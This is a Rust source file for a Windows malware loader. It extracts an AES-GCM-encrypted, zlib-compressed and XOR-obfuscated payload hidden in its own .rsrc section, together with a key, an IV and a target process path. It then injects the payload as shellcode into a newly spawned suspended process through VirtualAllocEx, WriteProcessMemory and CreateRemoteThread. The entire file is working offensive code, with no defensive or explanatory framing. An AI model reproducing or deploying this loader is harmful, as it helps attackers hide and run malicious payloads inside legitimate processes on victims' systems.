

use flate2::read::ZlibDecoder;
use anyhow::{Context, Result, bail};
use std::{ptr, mem, env, fs::File, ffi::CString, io::{Read, Seek, SeekFrom}};


use aes_gcm::{
	Aes256Gcm, 
	Nonce, 
	KeyInit, 
	aead::{Aead, generic_array::GenericArray}};

use winapi::um::{
	synchapi::{WaitForSingleObject, Sleep},
	errhandlingapi::GetLastError,
	processthreadsapi::{TerminateProcess, CreateRemoteThread, CreateProcessA, ResumeThread,STARTUPINFOA, PROCESS_INFORMATION},
	memoryapi::{VirtualAllocEx, WriteProcessMemory},
	handleapi::CloseHandle,
	winbase::CREATE_SUSPENDED,
	winnt::{PVOID, MEM_RESERVE, PAGE_EXECUTE_READWRITE, MEM_COMMIT}
};


// importing our PE parser 

use modules::pe_parser;




// Extract the embedded payload from .rsrc section

fn Xtract() -> Result<(Vec<u8>, String)> {

	let exe_path = env::current_exe().context("Failed to get the executable path")?;
    let pe = pe_parser::PEFile::from_file(&exe_path).context("Failed to parse the PE file")?;


    let target_section = pe.sections.iter()
        .find(|section| section.Name.starts_with(b".rsrc"))
        .context("[!] .rsrc section is not found")?;
    
    let section_name = String::from_utf8_lossy(&target_section.Name);
    let raw_offset = target_section.PointerToRawData as usize;
    let raw_size = target_section.SizeOfRawData as usize;

    println!("[+] Found section: '{}'", section_name.trim_end_matches('\0'));
    println!("    Raw offset: 0x{:X}", raw_offset);
    println!("    Raw size: {} bytes", raw_size);

	let mut file = File::open(&exe_path)?;

    file.seek(SeekFrom::Start(raw_offset as u64))
        .context("Failed to seek to .rsrc section")?;

    let mut section_data = vec![0u8; raw_size];
    file.read_exact(&mut section_data)
        .context("Failed to read .rsrc section")?;


 	// Find DATA marker
    let data_pos = section_data.windows(4)
        .position(|window| window == b"DATA")
        .context("DATA marker not found in .rsrc section")?;
    
    // Extract payload size
    let size_start = data_pos + 4;
    if size_start + 4 > section_data.len() {
        anyhow::bail!("Invalid payload size field");
    }
    
    let payload_size = u32::from_le_bytes([
        section_data[size_start],
        section_data[size_start + 1],
        section_data[size_start + 2],
        section_data[size_start + 3],
    ]) as usize;
    
    let payload_start = size_start + 4;
    let payload_end = payload_start + payload_size;
    
    
    let encrypted_payload = &section_data[payload_start..payload_end];
    

    // Find ARGS marker after payload
	
	let args_pos = section_data[payload_end..].windows(4)
	    .position(|window| window == b"ARGS")
	    .map(|pos| pos + payload_end)
	    .context("ARGS marker not found")?;

	let args_size_start = args_pos + 4;
	if args_size_start + 4 > section_data.len() {
	    anyhow::bail!("Invalid args size field");
	}

	let args_size = u32::from_le_bytes([
	    section_data[args_size_start],
	    section_data[args_size_start + 1],
	    section_data[args_size_start + 2],
	    section_data[args_size_start + 3],
	]) as usize;

	let args_start = args_size_start + 4;
	let args_end = args_start + args_size;

	if args_end > section_data.len() {
	    anyhow::bail!("Args extraction out of bounds");
	}

	let args_bytes = &section_data[args_start..args_end];
	let hollow_process = String::from_utf8_lossy(args_bytes).to_string();




    // Find KEY marker after payload
    let key_pos = section_data[args_end..].windows(4)
        .position(|window| window == b"KEY_")
        .map(|pos| pos + args_end)
        .context("KEY_ marker not found")?;
    
    let key_start = key_pos + 4;
    let key_end = key_start + 32;
    if key_end > section_data.len() {
        anyhow::bail!("Key extraction out of bounds");
    }
    let key: [u8; 32] = section_data[key_start..key_end].try_into()?;
    
    // Find IV marker after key
    let iv_pos = section_data[key_end..].windows(4)
        .position(|window| window == b"IV__")
        .map(|pos| pos + key_end)
        .context("IV__ marker not found")?;
    
    let iv_start = iv_pos + 4;
    let iv_end = iv_start + 12;
    if iv_end > section_data.len() {
        anyhow::bail!("IV extraction out of bounds");
    }
    let iv: [u8; 12] = section_data[iv_start..iv_end].try_into()?;
    

    
    println!("[+] Successfully extracted:");
    println!("    Payload size: {} bytes", payload_size);
    println!("    Key: {:02X?}...", &key[..8]);
    println!("    IV: {:02X?}", iv);
    
    // Now decrypt (you need to implement this)
    let decrypted = decrypt(encrypted_payload, &key, &iv)
        .context("Failed to decrypt payload")?;
    
    println!("[+] Decrypted payload size: {} bytes", decrypted.len());
    
    Ok((decrypted, hollow_process))

}



// Decompress and decrypt the embedded data

fn decrypt (data: &[u8], key: &[u8; 32], iv: &[u8; 12]) -> Result<Vec<u8>> {

	let cipher = Aes256Gcm::new_from_slice(key)
			.map_err(|e| {println!("[!] Error: {:?}", e);anyhow::anyhow!("[!] Failed to created cipher!")})?;
	let nonce  = GenericArray::from_slice(iv);

	let compressed = cipher.decrypt(nonce, data)
			.map_err(|e| {println!("[!] Error: {:?}", e);anyhow::anyhow!("[!] Failed to decrypt data!")})?;


	let mut decoder = ZlibDecoder::new(&compressed[..]);
	let mut decomp  = Vec::new();

	decoder.read_to_end(&mut decomp)?;
	let mut deobf = Vec::with_capacity(decomp.len());

	let xor_key: u8 = 0xAA;

	for byte in decomp {
			deobf.push(byte ^ xor_key)
		};

	Ok(deobf)

}



pub fn hollow(shellcode: &[u8], process_path: &str) -> Result<()> {
   
    println!("[+] Starting hollowing procedure");

    let process_cstr = CString::new(process_path)
        .context("Failed to create CString from process name")?;
    
    let mut startup_info: STARTUPINFOA = unsafe { mem::zeroed() };    
    let mut process_info: PROCESS_INFORMATION = unsafe { mem::zeroed() };
    
    startup_info.cb = mem::size_of::<STARTUPINFOA>() as u32;

    let success = unsafe {
        CreateProcessA(
        	ptr::null_mut(),
            process_cstr.as_ptr() as *mut i8,        
            ptr::null_mut(),                
            ptr::null_mut(),               
            false as i32,              
            CREATE_SUSPENDED,             
            ptr::null_mut(),          
            ptr::null_mut(),               
            &mut startup_info,
            &mut process_info
        )
    };
    
    if success == 0 {
        let err = unsafe { GetLastError() };
        bail!("CreateProcess failed: {} ", err);
    }

    unsafe {

        let remote_addr = VirtualAllocEx(
            process_info.hProcess,
            ptr::null_mut(),
            shellcode.len(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        );
        
        if remote_addr.is_null() {
            bail!("Failed to allocate memory via VirtualAllocEx");
        }
        
        println!("[*] Memory allocated successfully");

        let mut written: usize = 0;
        let write_ok = WriteProcessMemory(
            process_info.hProcess,
            remote_addr,
            shellcode.as_ptr() as PVOID,
            shellcode.len(),
            &mut written,
        );
        
        if write_ok == 0 || written != shellcode.len() {
            bail!("Failed to write shellcode to the allocated memory space!");
        }
        
        println!("[*] Shellcode written to the allocated memory space");

        let mut thread_id: u32 = 0;
        let thread_handle = CreateRemoteThread(
            process_info.hProcess,
            ptr::null_mut(),
            0,
            Some(std::mem::transmute(remote_addr as usize)),
            ptr::null_mut(),
            0,
            &mut thread_id,
        );
        
        if thread_handle.is_null() {
            println!("[-] Failed to create remote thread");
            TerminateProcess(process_info.hProcess, 1);

        } else {
            println!("[+] Thread created in the suspended process!");
            
            // Wait for execution
            WaitForSingleObject(thread_handle, 2000);
            
            
            CloseHandle(thread_handle);
            ResumeThread(process_info.hThread);
            
            Sleep(1000);
            
        }
        
        CloseHandle(process_info.hProcess);
        CloseHandle(process_info.hThread);
    }

    Ok(())
}




fn main() -> Result<()> {

    println!("[*] Extracting the embedded payload ...");
	let (shellcode, process_path) = Xtract()?;

	println!("[+] The target process : {:?}", &process_path);
    hollow(&shellcode, &process_path)?;

	Ok(())
}